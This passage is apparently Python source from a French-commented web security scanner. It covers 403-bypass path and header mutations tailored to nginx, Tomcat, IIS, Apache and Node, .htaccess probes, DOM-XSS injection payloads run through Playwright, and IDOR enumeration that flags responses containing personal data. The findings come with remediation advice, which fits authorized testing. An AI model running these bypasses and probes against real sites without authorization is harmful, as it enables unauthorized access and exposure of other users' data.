                h["Cookie"] = "; ".join(f"{k}={v}" for k, v in http._auth_cookies.items())
            resp = fn(url, headers=h, timeout=timeout, allow_redirects=True, verify=False)
            return {"status": resp.status_code, "body": resp.text,
                    "size": len(resp.text), "url": str(resp.url)}
        else:
            hdrs = {"User-Agent": http.ua}
            if http._auth_cookies:
                hdrs["Cookie"] = "; ".join(f"{k}={v}" for k, v in http._auth_cookies.items())
            req = urllib.request.Request(url, headers=hdrs, method=method)
            ctx = ssl.create_default_context()
            ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
            body = resp.read().decode(errors="replace")
            return {"status": resp.status, "body": body, "size": len(body), "url": resp.url}
    except urllib.error.HTTPError as e:
        body = (e.read().decode(errors="replace") if e.fp else "")
        return {"status": e.code, "body": body, "size": len(body), "url": url}
    except Exception:
        return None


def _body_snippet(body: str, n: int = 160) -> str:
    """Extrait un résumé lisible d'un corps HTML pour le diff terminal."""
    clean = re.sub(r'<[^>]+>', ' ', body or "")
    clean = re.sub(r'\s+', ' ', clean).strip()
    return clean[:n]

def _body_hash(body: str) -> str:
    return hashlib.md5((body or "").encode(errors="replace")).hexdigest()

def _is_bypass_success(r: dict, hash_403: str, hash_404: str, size_404: int) -> bool:
    """Bypass confirmé ssi : status OK, contenu différent des baselines, pas de keywords erreur."""
    if not r:
        return False
    s = r["status"]
    if s not in (200, 201, 206, 301, 302, 307):
        return False
    body = r.get("body", "")
    bh = _body_hash(body)
    # Même contenu que la baseline 403 ou 404 → faux positif
    if bh == hash_403 or bh == hash_404:
        return False
    # Taille trop proche du 404 baseline
    if size_404 > 0 and abs(r["size"] - size_404) < 100:
        return False
    # Mots-clés d'erreur génériques dans le corps → faux positif déguisé en 200
    bl = body.lower()
    for kw in ("forbidden", "access denied", "not authorized",
               "you don't have permission", "404 not found",
               "page not found", "no such file", "error 403", "error 404"):
        if kw in bl:
            return False
    return True


def _build_path_variant(template: str, path: str) -> str:
    """Applique un template de mutation de chemin."""
    clean = path.lstrip("/")
    upper = clean.upper()
    # mixed case : alterne majuscule/minuscule
    mixed = "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(clean))
    return (template
            .replace("{path}", clean)
            .replace("{PATH}", upper)
            .replace("{path_mixed}", mixed))


def _bypass_server_type(state) -> str:
    """Détecte le serveur web depuis le header Server + les technologies identifiées."""
    combined = (state.server_header or "").lower()
    combined += " " + " ".join(t.name.lower() for t in state.technologies)
    if "apache"  in combined: return "apache"
    if "nginx"   in combined: return "nginx"
    if "tomcat"  in combined or "spring" in combined or "jetty" in combined: return "tomcat"
    if "iis"     in combined or "microsoft" in combined: return "iis"
    if "node"    in combined or "express"   in combined: return "node"
    return "unknown"

# Mutations supplémentaires spécifiques par serveur
_403_SERVER_MUTATIONS: Dict[str, list] = {
    "nginx": [
        ("/{path}%c0%af",          "nginx: overlong slash"),
        ("/{path}%e0%80%af",       "nginx: overlong slash 2"),
        ("/..%2F{path}",           "nginx: encoded traversal"),
        ("/{path}:%80",            "nginx: invalid byte"),
        ("/{path}%0a",             "nginx: newline suffix"),
    ],
    "tomcat": [
        ("/{path};x=y",            "tomcat: matrix param"),
        ("/{path};jsessionid=X",   "tomcat: jsessionid"),
        ("/;/{path}",              "tomcat: leading semi"),
        ("/{path}%3b/",            "tomcat: encoded semi"),
        ("/{path}/..;/",           "tomcat: dot-semi traversal"),
        ("/{path}%3Bjsessionid=X", "tomcat: encoded jsessionid"),
    ],
    "iis": [
        ("/{path}.",               "iis: trailing dot"),
        ("/{path}%20",             "iis: trailing space"),
        ("/{path}:$I30:$INDEX_ALLOCATION", "iis: NTFS stream"),
        ("/{path}::$DATA",         "iis: NTFS data stream"),
        ("/{path}~1",              "iis: short name ~1"),
        ("/{PATH}",                "iis: uppercase path"),
    ],
    "apache": [
        ("/{path}%0d%0a",          "apache: CRLF"),
        ("/cgi-bin/../{path}",     "apache: cgi-bin traversal"),
        ("/{path}%3f",             "apache: encoded ?"),
        ("/{path}%23",             "apache: encoded #"),
    ],
    "node": [
        ("/{path}%2F",             "node: encoded slash"),
        ("/{path}+",               "node: plus sign"),
        ("/{path}%2b",             "node: encoded plus"),
        ("/{path}%252f",           "node: double-encoded slash"),
    ],
}

def _ht_variants(base: str, path: str) -> list:
    """Variantes spécifiques pour les fichiers .ht* en 403."""
    return [
        (f"{base}{path}%0a",         "htaccess: newline suffix"),
        (f"{base}{path}%0d",         "htaccess: CR suffix"),
        (f"{base}{path}.",           "htaccess: trailing dot"),
        (f"{base}{path}~",           "htaccess: vim backup"),
        (f"{base}{path}.bak",        "htaccess: .bak"),
        (f"{base}{path}.orig",       "htaccess: .orig"),
        (f"{base}{path}.save",       "htaccess: .save"),
        (f"{base}{path}x",           "htaccess: extra char"),
        (f"{base}/index.php?file={path}", "htaccess: PHP file param"),
        (f"{base}/index.php?page={path}", "htaccess: PHP page param"),
        (f"{base}/server-status",    "htaccess: server-status fallback"),
    ]


def mod_bypass403(state, http, tor, targets=None):
    """Teste des techniques de bypass 403/401 sur les URLs bloquées détectées."""
    log_section("MODULE BYPASS 403 — Contournement des accès interdits")

    # ── 0. Détection serveur → techniques ciblées ────────────────
    server_type = _bypass_server_type(state)
    extra_mutations = _403_SERVER_MUTATIONS.get(server_type, [])
    all_path_mutations = _403_PATH_MUTATIONS + extra_mutations
    if server_type != "unknown":
        log_info(f"Serveur détecté: {X.BD}{server_type.upper()}{X.W} "
                 f"→ +{len(extra_mutations)} mutations ciblées")

    # ── 1. Collecte des cibles 403/401 ───────────────────────────
    if targets is None:
        targets = set()

        for f in state.findings:
            if f.url and f.url.startswith("http"):
                targets.add(f.url)

        for ep in state.endpoints:
            if ep.url and ep.url.startswith("http"):
                r = http.get(ep.url, timeout=6, retries=0)
                if r and r["status"] in (401, 403):
                    targets.add(ep.url)

        quick_paths = [
            "/admin", "/admin/", "/administrator", "/panel", "/dashboard",
            "/api/admin", "/api/internal", "/api/v1/admin", "/api/v2/admin",
            "/console", "/management", "/actuator", "/actuator/env",
            "/actuator/health", "/actuator/mappings", "/.git/HEAD",
            "/server-status", "/server-info", "/phpinfo.php",
            "/wp-admin", "/wp-login.php", "/xmlrpc.php",
            "/private", "/secret", "/backup", "/config",
            "/.htaccess", "/.htpasswd", "/.htgroups", "/.htdigest",
            "/.htaccess.bak", "/.htaccess.orig", "/.htaccess.save",
            "/.htaccess~", "/.htaccess.swp", "/.htpasswd.bak", "/.htpasswd~",
        ]
        with ThreadPoolExecutor(max_workers=20) as pool:
            futs = {pool.submit(http.get, f"{state.base_url}{p}", 6, 0): p
                    for p in quick_paths}
            for fut in as_completed(futs):
                r = fut.result()
                if r and r["status"] in (401, 403):
                    targets.add(f"{state.base_url}{futs[fut]}")

    if not targets:
        log_ok("Aucune URL 403/401 détectée — module bypass skippé")
        return

    log_info(f"{len(targets)} URL(s) 403/401 × {len(all_path_mutations)+len(_403_HEADER_PAYLOADS)+len(_403_METHOD_OVERRIDE)} techniques")

    # ── 2. Baselines par host (calculées une seule fois) ─────────
    host_baselines: Dict[str, tuple] = {}  # host → (hash_403_url, hash_404, size_404)
    # NB: hash_403 est par URL, pas par host — recalculé en dessous

    def _baseline_404(base: str) -> tuple:
        if base in host_baselines:
            return host_baselines[base]
        fake = http.get(f"{base}/__nonexistent_{int(time.time())}__", timeout=6, retries=0)
        body_404 = fake.get("body", "") if fake else ""
        t = (_body_hash(body_404), fake["size"] if fake else 0)
        host_baselines[base] = t
        return t

    # ── 3. Fonction de test d'une technique ──────────────────────
    def _run_task(kind: str, desc: str, url: str, hdrs: dict,
                  hash_403: str, hash_404: str, size_404: int) -> Optional[tuple]:
        if kind == "method":
            r = _bypass_method(url, hdrs.get("__method__", "HEAD"), http)
        else:
            r = _bypass_raw_get(url, {k: v for k, v in hdrs.items() if k != "__method__"}, http)
        if not r:
            return None
        if not _is_bypass_success(r, hash_403, hash_404, size_404):
            return None
        if kind == "htaccess":
            body = r.get("body", "")
            ht_kw = ["AuthType","Require","Deny","Allow","RewriteRule","Options","Order","Satisfy"]
            if not any(kw in body for kw in ht_kw) and r["status"] != 200:
                return None
        return (kind, desc, url, {k: v for k, v in hdrs.items() if k != "__method__"}, r)

    # ── 4. Boucle principale — parallélisée par URL ───────────────
    all_bypassed = []

    for target_url in list(targets)[:40]:
        parsed = urllib.parse.urlparse(target_url)
        path   = parsed.path or "/"
        base   = f"{parsed.scheme}://{parsed.netloc}"

        # Baselines pour cette URL
        r403   = _bypass_raw_get(target_url, {}, http, timeout=6)
        hash_403 = _body_hash(r403.get("body", "") if r403 else "")
        hash_404, size_404 = _baseline_404(base)

        log_sub(f"→ {target_url[-70:]}")

        # Construire la liste plate de toutes les tâches pour cette URL
        tasks = []

        for template, desc in all_path_mutations:
            vp = _build_path_variant(template, path)
            if vp.startswith("http"):
                vurl = vp
            elif vp.startswith("//"):
                vurl = f"{parsed.scheme}:{vp}"
            else:
                vurl = f"{base}{vp}"
                if parsed.query:
                    vurl += f"?{parsed.query}"
            tasks.append(("path", desc, vurl, {}))

        for hdr_tmpl, desc in _403_HEADER_PAYLOADS:
            hdrs = {k: v.replace("{path}", path) for k, v in hdr_tmpl.items()}
            tasks.append(("header", desc, target_url, hdrs))

        for method in _403_METHOD_OVERRIDE:
            tasks.append(("method", f"Method {method}", target_url,
                           {"__method__": method}))

        if re.search(r'/\.ht', path, re.I):
            for ht_url, ht_desc in _ht_variants(base, path):
                tasks.append(("htaccess", ht_desc, ht_url, {}))

        log_verbose(f"  {len(tasks)} techniques (path/header/method) → {target_url[-60:]}")
        # Exécution parallèle de toutes les techniques pour cette URL
        found_for_url = []
        with ThreadPoolExecutor(max_workers=20) as pool:
            futs = {
                pool.submit(_run_task, kind, desc, url, hdrs,
                            hash_403, hash_404, size_404): desc
                for kind, desc, url, hdrs in tasks
            }
            for fut in as_completed(futs):
                res = fut.result()
                if res:
                    found_for_url.append(res)

        if not found_for_url:
            log_info("  Aucun bypass trouvé")
            continue

        # ── 5. Affichage avec diff de contenu ────────────────────
        tag_colors = {"path":"PATH","header":"HEADER","method":"METHOD","htaccess":"HTACCESS"}
        for kind, desc, burl, hdrs, r in found_for_url:
            tag   = tag_colors.get(kind, kind.upper())
            snip  = _body_snippet(r.get("body", ""))
            log_ok(f"  [{tag}] {desc} → HTTP {r['status']} ({r['size']}B)")
            if snip:
                _console_print(f"       {X.DIM}↳ {snip}{X.W}")

            hdr_str  = " | ".join(f"{k}: {v}" for k, v in hdrs.items())
            evidence = burl + (f" | {hdr_str}" if hdr_str else "")
            if snip:
                evidence += f"\n↳ {snip}"

            state.add(Finding(
                severity="HAUT",
                category="bypass403",
                title=f"Bypass 403 — {desc}",
                detail=f"Accès obtenu via: {desc} | HTTP {r['status']}",
                url=burl,
                evidence=evidence[:300],
                remediation=(
                    "Contrôle d'accès côté serveur applicatif, pas uniquement au niveau proxy. "
                    "Ne pas se fier aux headers X-Forwarded-* pour l'autorisation. "
                    "Normaliser les chemins (decoded, lowercase) avant toute vérification ACL. "
                    "Apache: utiliser <Directory> avec AuthType plutôt que <Files>. "
                    "Nginx: utiliser auth_request ou allow/deny avec real_ip_header correctement configuré."
                ),
                cvss=CVSS_PRESETS["HAUT_IDOR"],
            ))
            all_bypassed.append((desc, burl, hdrs, r["status"]))

    log_section(f"Bypass 403 — {len(all_bypassed)} bypass confirmé(s) | serveur: {server_type}")
    for desc, url, _, status in all_bypassed:
        _console_print(f"  {X.G}✓{X.W} [{status}] {desc} → {url[:80]}")


# ══════════════════════════════════════════════════════════════════
# PLAYWRIGHT BROWSER MODULE
# ══════════════════════════════════════════════════════════════════

class PlaywrightSession:
    """Headless browser session via Playwright — JS-rendered crawl, DOM-XSS, screenshots."""

    # Payload inoffensif qui laisse une trace lisible dans le DOM sans exécuter quoi que ce soit
    _DOM_MARKER = "WVHXSS7331"
    _DOM_PAYLOADS = [
        f'"><img src=x onerror=window.__xss_{_DOM_MARKER}=1>',
        f"'><svg onload=window.__xss_{_DOM_MARKER}=1>",
        f"javascript:window.__xss_{_DOM_MARKER}=1",
        f"{_DOM_MARKER}<script>window.__xss_{_DOM_MARKER}=1</script>",
    ]

    def __init__(self, state, headless=True, timeout=20000):
        self.state = state
        self.headless = headless
        self.timeout = timeout
        self._pw = None
        self._browser = None
        self._context = None
        self._screenshots_dir = os.path.join(state.output_dir, "screenshots")
        os.makedirs(self._screenshots_dir, exist_ok=True)

    def __enter__(self):
        self._pw = sync_playwright().start()
        self._browser = self._pw.chromium.launch(
            headless=self.headless,
            args=["--disable-web-security", "--no-sandbox", "--ignore-certificate-errors"],
        )
        self._context = self._browser.new_context(
            ignore_https_errors=True,
            user_agent=(
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
            ),
        )
        self._context.set_default_timeout(self.timeout)
        return self

    def __exit__(self, *_):
        try:
            if self._context: self._context.close()
            if self._browser: self._browser.close()
            if self._pw: self._pw.stop()
        except Exception:
            pass

    # ── helpers ──────────────────────────────────────────────────

    def new_page(self):
        return self._context.new_page()

    def inject_auth_cookies(self, cookies: dict, domain: str):
        """Injecte des cookies d'auth depuis SmartHTTP dans le contexte Playwright."""
        for name, value in cookies.items():
            try:
                self._context.add_cookies([{
                    "name": name, "value": value,
                    "domain": domain, "path": "/",
                    "httpOnly": False, "secure": False,
                }])
            except Exception:
                pass

    def harvest_cookies(self) -> dict:
        """Récupère tous les cookies du contexte pour les réinjecter dans SmartHTTP."""
        out = {}
        try:
            for c in self._context.cookies():
                out[c["name"]] = c["value"]
        except Exception:
            pass
        return out

    def screenshot(self, page, name: str):
        try:
            path = os.path.join(self._screenshots_dir, f"{name}.png")
            page.screenshot(path=path, full_page=True)
            return path
        except Exception:
            return None

    # ── browser login ────────────────────────────────────────────

    def browser_login(self, login_url: str, username: str, password: str) -> bool:
        """Tente un login via le navigateur — gère les SPAs / JS forms."""
        page = self.new_page()
        try:
            log_info(f"[Browser] Login → {login_url}")
            page.goto(login_url, wait_until="networkidle")

            # Trouver les champs username/password heuristiquement
            user_sel = (
                'input[type="email"], input[type="text"][name*="user"], '
                'input[type="text"][name*="login"], input[type="text"][name*="email"], '
                'input[autocomplete="username"], input[id*="user"], input[id*="login"]'
            )
            pass_sel = 'input[type="password"]'

            user_el = page.query_selector(user_sel)
            pass_el = page.query_selector(pass_sel)

            if not user_el or not pass_el:
                log_warn("[Browser] Champs de login non trouvés")
                return False

            user_el.fill(username)
            pass_el.fill(password)

            # Cliquer sur le bouton submit ou appuyer Enter
            submit = page.query_selector(
                'button[type="submit"], input[type="submit"], button:has-text("Login"), '
                'button:has-text("Sign in"), button:has-text("Connexion")'
            )
            if submit:
                submit.click()
            else:
                pass_el.press("Enter")

            page.wait_for_load_state("networkidle")
            self.screenshot(page, "browser_login_result")

            # Heuristique succès : pas de champ password visible + pas sur la même page
            still_pw = page.query_selector(pass_sel)
            if not still_pw:
                log_ok("[Browser] Login réussi (champ password disparu)")
                return True
            # Ou URL a changé
            if page.url != login_url:
                log_ok(f"[Browser] Login → redirigé vers {page.url}")
                return True
            log_warn("[Browser] Login potentiellement échoué")
            return False
        except PWTimeout:
            log_warn("[Browser] Login timeout")
            return False
        finally:
            page.close()

    # ── JS-rendered crawl ─────────────────────────────────────────

    def crawl_page(self, url: str) -> tuple:
        """Charge une page avec JS, extrait links + forms + params + requêtes réseau XHR/fetch.
        Retourne (links, params, endpoints, html, network_requests).
        """
        page = self.new_page()
        links, params, endpoints = set(), set(), []
        html = ""
        network_requests: List[dict] = []

        def _on_request(req):
            if req.resource_type in ("xhr", "fetch", "websocket"):
                network_requests.append({
                    "url":       req.url,
                    "method":    req.method,
                    "post_data": req.post_data or "",
                    "headers":   dict(req.headers),
                })

        page.on("request", _on_request)

        try:
            page.goto(url, wait_until="networkidle", timeout=self.timeout)
            html = page.content()

            # Links depuis le DOM live (après JS)
            for href in page.eval_on_selector_all("a[href]", "els => els.map(e => e.href)"):
                href = str(href)
                norm = _normalize_url(href, self.state.base_url, self.state.domain)
                if norm:
                    links.add(norm)

            # Liens depuis les scripts JS inline (router SPA)
            for src in page.eval_on_selector_all(
                    "script:not([src])", "els => els.map(e => e.textContent)"):
                for m in re.finditer(r'["\']/((?:api|v\d+|graphql)[^"\'?#\s]{1,80})["\']', src):
                    norm = _normalize_url("/" + m.group(1), self.state.base_url, self.state.domain)
                    if norm:
                        links.add(norm)
                        self.state.discovered_api_paths.add(m.group(1))
                        self.state.has_api = True

            # Forms depuis le DOM live
            forms_data = page.evaluate("""() => {
                return Array.from(document.forms).map(f => ({
                    action: f.action || '',
                    method: (f.method || 'GET').toUpperCase(),
                    inputs: Array.from(f.elements)
                        .filter(e => e.name)
                        .map(e => e.name)
                }));
            }""")
            for fd in forms_data:
                action = _normalize_url(fd["action"], self.state.base_url, self.state.domain) or url
                ep = Endpoint(
                    url=action,
                    method=fd["method"],
                    params=fd["inputs"],
                    source=url,
                    is_form=True,
                )
                endpoints.append(ep)
                params.update(fd["inputs"])

            # Params depuis les URLs collectées
            for link in links:
                parsed = urllib.parse.urlparse(link)
                for k in urllib.parse.parse_qs(parsed.query):
                    if re.match(r'^[a-zA-Z_][a-zA-Z0-9_\-]{0,40}$', k):
                        params.add(k)

            # Params depuis les requêtes réseau interceptées
            for nr in network_requests:
                parsed_nr = urllib.parse.urlparse(nr["url"])
                for k in urllib.parse.parse_qs(parsed_nr.query):
                    if re.match(r'^[a-zA-Z_][a-zA-Z0-9_\-]{0,40}$', k):
                        params.add(k)
                if nr["post_data"]:
                    try:
                        jd = json.loads(nr["post_data"])
                        if isinstance(jd, dict):
                            params.update(jd.keys())
                    except Exception:
                        for k in re.findall(r'([a-zA-Z_][a-zA-Z0-9_]{1,39})=', nr["post_data"]):
                            params.add(k)

        except PWTimeout:
            log_warn(f"[Browser] Timeout: {url}")
        except Exception as e:
            log_warn(f"[Browser] Erreur crawl {url}: {e}")
        finally:
            page.close()
        return links, params, endpoints, html, network_requests

    # ── DOM-XSS detection ─────────────────────────────────────────

    def test_dom_xss(self, url: str, param: str) -> Optional[str]:
        """Injecte un marqueur dans ?param= et vérifie si window.__xss_ est défini."""
        page = self.new_page()
        try:
            for payload in self._DOM_PAYLOADS:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                try:
                    page.goto(test_url, wait_until="domcontentloaded", timeout=self.timeout)
                    triggered = page.evaluate(
                        f"() => !!(window['__xss_{self._DOM_MARKER}'])"
                    )
                    if triggered:
                        return payload
                except PWTimeout:
                    continue
                except Exception:
                    continue
        finally:
            page.close()
        return None


def mod_browser(state, http, args):
    """Module Playwright — crawl JS-rendered, DOM-XSS, screenshots, browser auth."""
    if not HAS_PLAYWRIGHT:
        log_warn("Playwright non installé — pip install playwright && playwright install chromium")
        return

    log_section("MODULE BROWSER — Playwright JS Crawler")

    headless = not getattr(args, "browser_head", False)

    with PlaywrightSession(state, headless=headless) as pw:

        # ── 1. Sync auth cookies SmartHTTP → Playwright ──────────
        if http._auth_cookies:
            pw.inject_auth_cookies(http._auth_cookies, state.domain)
            log_ok(f"[Browser] {len(http._auth_cookies)} cookies d'auth injectés")

        # ── 2. Browser login si demandé et pas encore authentifié ─
        if (not http._authenticated
                and getattr(args, "auth_url", None)
                and getattr(args, "auth_user", None)
                and getattr(args, "auth_pass", None)):
            login_url = (args.auth_url if args.auth_url.startswith("http")
                         else state.base_url + args.auth_url)
            ok = pw.browser_login(login_url, args.auth_user, args.auth_pass)
            if ok:
                # Réinjecter les cookies récupérés dans SmartHTTP
                browser_cookies = pw.harvest_cookies()
                http._auth_cookies.update(browser_cookies)
                http._authenticated = True
                if HAS_REQUESTS and http._session:
                    http._session.cookies.update(browser_cookies)
                log_ok(f"[Browser] {len(browser_cookies)} cookies récupérés → SmartHTTP")

        # ── 3. JS-rendered crawl sur les URLs déjà connues ───────
        urls_to_crawl = list(state.crawled_urls)[:50]  # limite raisonnable
        if not urls_to_crawl:
            urls_to_crawl = [state.base_url]

        log_info(f"[Browser] Crawl JS de {len(urls_to_crawl)} page(s)...")
        new_links_total = set()
        all_network_requests: List[dict] = []

        _SKIP_EXTS = ('.mp4', '.mp3', '.avi', '.mov', '.mkv', '.webm', '.ogg',
                      '.flv', '.wmv', '.m4v', '.pdf', '.zip', '.gz', '.tar',
                      '.rar', '.7z', '.exe', '.dmg', '.iso', '.bin',
                      '.jpg', '.jpeg', '.png', '.gif', '.webp', '.svg',
                      '.ico', '.bmp', '.tiff', '.avif', '.woff', '.woff2',
                      '.ttf', '.eot', '.css')

        for i, url in enumerate(urls_to_crawl):
            if url.split('?')[0].lower().endswith(_SKIP_EXTS):
                continue
            links, params, endpoints, html, net_reqs = pw.crawl_page(url)

            # Nouvelles URLs découvertes grâce au JS
            before = len(state.crawled_urls)
            for lnk in links:
                state.crawled_urls.add(lnk)
            new_count = len(state.crawled_urls) - before
            if new_count:
                log_ok(f"[Browser] {url} → +{new_count} nouvelles URLs (JS-rendered)")

            new_links_total.update(links)
            state.endpoints.extend(endpoints)
            state.discovered_params.update(params)
            all_network_requests.extend(net_reqs)

            # Screenshot de la première page et chaque 10ème
            if (i == 0 or i % 10 == 0) and not url.split('?')[0].lower().endswith(_SKIP_EXTS):
                page_tmp = pw.new_page()
                try:
                    page_tmp.goto(url, wait_until="networkidle", timeout=20000)
                    shot = pw.screenshot(page_tmp, f"page_{i:03d}")
                    if shot:
                        log_info(f"[Browser] Screenshot → {shot}")
                except Exception as _e_shot:
                    log_warn(f"[Browser] Screenshot échoué pour {url}: {_e_shot}")
                finally:
                    page_tmp.close()

        log_ok(f"[Browser] Crawl JS terminé — {len(new_links_total)} liens, "
               f"{len(all_network_requests)} requêtes réseau interceptées")

        # ── Analyse des requêtes XHR/fetch interceptées ──────────
        if all_network_requests:
            log_sub("Endpoints découverts via interception réseau")
            seen_net = set()
            net_new = 0
            for nr in all_network_requests:
                nr_url = nr["url"]
                parsed_nr = urllib.parse.urlparse(nr_url)
                # Garder seulement les requêtes vers le même domaine
                if state.domain not in parsed_nr.netloc:
                    continue
                key = (parsed_nr.netloc, parsed_nr.path, nr["method"])
                if key in seen_net:
                    continue
                seen_net.add(key)
                # Ajouter comme endpoint
                qs_params = list(urllib.parse.parse_qs(parsed_nr.query).keys())
                if nr["post_data"]:
                    try:
                        jd = json.loads(nr["post_data"])
                        if isinstance(jd, dict):
                            qs_params.extend(jd.keys())
                    except Exception:
                        pass
                ep = Endpoint(
                    url=parsed_nr.scheme + "://" + parsed_nr.netloc + parsed_nr.path,
                    method=nr["method"],
                    params=qs_params,
                    source="network-intercept",
                )
                state.endpoints.append(ep)
                state.discovered_api_paths.add(parsed_nr.path)
                state.has_api = True
                net_new += 1
                log_ok(f"  [NET] {nr['method']} {parsed_nr.path[:80]}")
            if net_new:
                log_ok(f"[Browser] {net_new} nouveaux endpoints API découverts via réseau")

        # ── 4. DOM-XSS sur les params découverts ─────────────────
        dom_xss_targets = []
        for ep in state.endpoints:
            if ep.params:
                dom_xss_targets.append((ep.url, ep.params))
        # Aussi les params GET des URLs crawlées
        for url in list(state.crawled_urls)[:80]:
            parsed = urllib.parse.urlparse(url)
            qs = urllib.parse.parse_qs(parsed.query)
            if qs:
                dom_xss_targets.append((parsed.scheme + "://" + parsed.netloc + parsed.path, list(qs.keys())))

        if dom_xss_targets:
            log_sub("DOM-XSS Detection")
            found_domxss = 0
            seen_dom = set()
            for base_url, param_list in dom_xss_targets[:30]:
                for param in param_list[:5]:
                    key = (base_url, param)
                    if key in seen_dom:
                        continue
                    seen_dom.add(key)
                    payload = pw.test_dom_xss(base_url, param)
                    if payload:
                        found_domxss += 1
                        state.add(Finding(
                            severity="HAUT",
                            category="xss",
                            title=f"DOM XSS — ?{param}=",
                            detail=f"Payload déclenché: {payload[:80]}",
                            url=base_url,
                            param=param,
                            evidence=payload,
                            remediation="Sanitiser l'entrée avant insertion dans le DOM — éviter innerHTML/eval avec données non fiables.",
                            cvss=CVSS_PRESETS["HAUT_XSS"],
                        ))
                        log_vuln("HAUT", f"DOM XSS confirmé: {base_url}?{param}=",
                                 evidence=payload)
            if not found_domxss:
                log_ok("[Browser] Aucun DOM XSS détecté")

        # Screenshot final de la page principale
        page_main = pw.new_page()
        try:
            page_main.goto(state.base_url, wait_until="networkidle", timeout=20000)
            shot = pw.screenshot(page_main, "main_page_final")
            if shot:
                log_ok(f"[Browser] Screenshot principal → {shot}")
        except Exception:
            pass
        finally:
            page_main.close()


# ══════════════════════════════════════════════════════════════════
# MODULE IDOR
# ══════════════════════════════════════════════════════════════════

_ID_PATH_RE  = re.compile(r'/(\d{1,10})(?:[/?#]|$)')
_ID_UUID_RE  = re.compile(r'/([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})(?:[/?#]|$)', re.I)
_ID_PARAM_RE = re.compile(r'(?:^|&)([\w\-]*(?:id|user|account|profile|order|invoice|item|doc|file|record|ticket)[\w\-]*)=(\d{1,12})', re.I)
_PII_SIGNALS = {"email","phone","mobile","address","password","token","credit","card",
                "ssn","dob","birth","name","firstname","lastname","username","user_id"}


def _idor_test_ids(orig_id: int) -> List[int]:
    candidates = {0, 1, 2, orig_id - 1, orig_id + 1, orig_id + 2,
                  orig_id * 2, 100, 1000, 9999}
    return [i for i in sorted(candidates) if i >= 0 and i != orig_id][:8]


def mod_idor(state, http, tor):
    log_section("MODULE IDOR — Insecure Direct Object Reference")

    targets = []  # (kind, url, meta)
    seen    = set()

    # ── Collecte dans les URLs crawlées ──────────────────────────
    for url in list(state.crawled_urls)[:300]:
        parsed = urllib.parse.urlparse(url)
        path   = parsed.path

        # Path numeric IDs
        for m in _ID_PATH_RE.finditer(path):
            key = path[:m.start(1)] + "{ID}" + path[m.end(1):]
            if key not in seen:
                seen.add(key)
                targets.append(("path_num", url, (m.start(1), m.end(1), int(m.group(1)))))

        # Path UUIDs
        for m in _ID_UUID_RE.finditer(path):
            key = "uuid:" + path[:m.start(1)] + "{UUID}"
            if key not in seen:
                seen.add(key)
                targets.append(("path_uuid", url, m.group(1)))

        # Query params
        for m in _ID_PARAM_RE.finditer(parsed.query):
            param, val = m.group(1), m.group(2)
            key = f"qp:{parsed.netloc}{parsed.path}:{param}"
            if key not in seen:
                seen.add(key)
                targets.append(("qparam", url, (param, int(val))))

    # ── Collecte dans les endpoints ───────────────────────────────
    for ep in state.endpoints:
        for p in ep.params:
            if re.search(r'(?:^|_)(id|uid|user|account|doc|file|order|invoice)(?:$|_)', p, re.I):
                key = f"ep:{ep.url}:{p}"
                if key not in seen:
                    seen.add(key)
                    targets.append(("ep_param", ep.url, (p, 1)))

    if not targets:
        log_ok("Aucun paramètre ID numérique détecté")
        return

    log_info(f"{len(targets)} cibles IDOR | test {len(_idor_test_ids(42))} IDs par cible")
    found = 0

    def _test_idor(task):
        kind, url, meta = task
        log_verbose(f"IDOR test [{kind}] {url[-80:]}")
        r_base = http.get(url, timeout=8, retries=0)
        if not r_base or r_base["status"] not in (200, 201):
            return None
        hash_base = _body_hash(r_base.get("body",""))
        parsed    = urllib.parse.urlparse(url)

        if kind == "path_num":
            start, end, orig_id = meta
            path = parsed.path
            prefix = f"{parsed.scheme}://{parsed.netloc}"
            qs     = f"?{parsed.query}" if parsed.query else ""
            for tid in _idor_test_ids(orig_id):
                test_url = prefix + path[:start] + str(tid) + path[end:] + qs
                r = http.get(test_url, timeout=8, retries=0)
                if r and r["status"] == 200 and _body_hash(r.get("body","")) != hash_base:
                    return (kind, url, test_url, orig_id, tid, r)

        elif kind == "path_uuid":
            uuid_orig = meta
            # Test a few predictable UUIDs
            for fake in ["00000000-0000-0000-0000-000000000000",
                         "00000000-0000-0000-0000-000000000001",
                         "ffffffff-ffff-ffff-ffff-ffffffffffff"]:
                test_url = url.replace(uuid_orig, fake)
                r = http.get(test_url, timeout=8, retries=0)
                if r and r["status"] == 200 and _body_hash(r.get("body","")) != hash_base:
                    return (kind, url, test_url, uuid_orig, fake, r)

        elif kind in ("qparam", "ep_param"):
            param, orig_id = meta
            for tid in _idor_test_ids(orig_id):
                qs_dict = dict(urllib.parse.parse_qsl(parsed.query))
                qs_dict[param] = str(tid)
                test_url = (f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                            f"?{urllib.parse.urlencode(qs_dict)}")
                r = http.get(test_url, timeout=8, retries=0)
                if r and r["status"] == 200 and _body_hash(r.get("body","")) != hash_base:
                    return (kind, url, test_url, orig_id, tid, r)
        return None

    with ThreadPoolExecutor(max_workers=15) as pool:
        futs = {pool.submit(_test_idor, t): t for t in targets[:50]}
        for fut in as_completed(futs):
            res = fut.result()
            if not res:
                continue
            kind, orig_url, test_url, orig_id, test_id, r = res
            body  = r.get("body", "")
            bl    = body.lower()
            has_pii = any(s in bl for s in _PII_SIGNALS)
            sev   = "CRITIQUE" if has_pii else "HAUT"
            cvss  = CVSS_PRESETS["CRITIQUE_IDOR"] if has_pii else CVSS_PRESETS["HAUT_IDOR"]
            snip  = _body_snippet(body)
            state.add(Finding(
                severity=sev, category="idor",
                title=f"IDOR — ID {orig_id}→{test_id} ({kind})",
                detail=f"Contenu différent accessible sans autorisation | HTTP {r['status']}",
                url=test_url,
                evidence=f"{test_url}\n↳ {snip}",
                remediation=(
                    "Vérifier l'autorisation de l'utilisateur courant pour chaque objet accédé. "
                    "Utiliser des identifiants non-prédictibles (UUID v4). "
                    "Implémenter un contrôle au niveau de la couche service, pas seulement route."
                ),
                cvss=cvss,
            ))
            log_vuln(sev, f"IDOR: {test_url[-70:]}", evidence=f"ID {orig_id}→{test_id}")
            if snip:
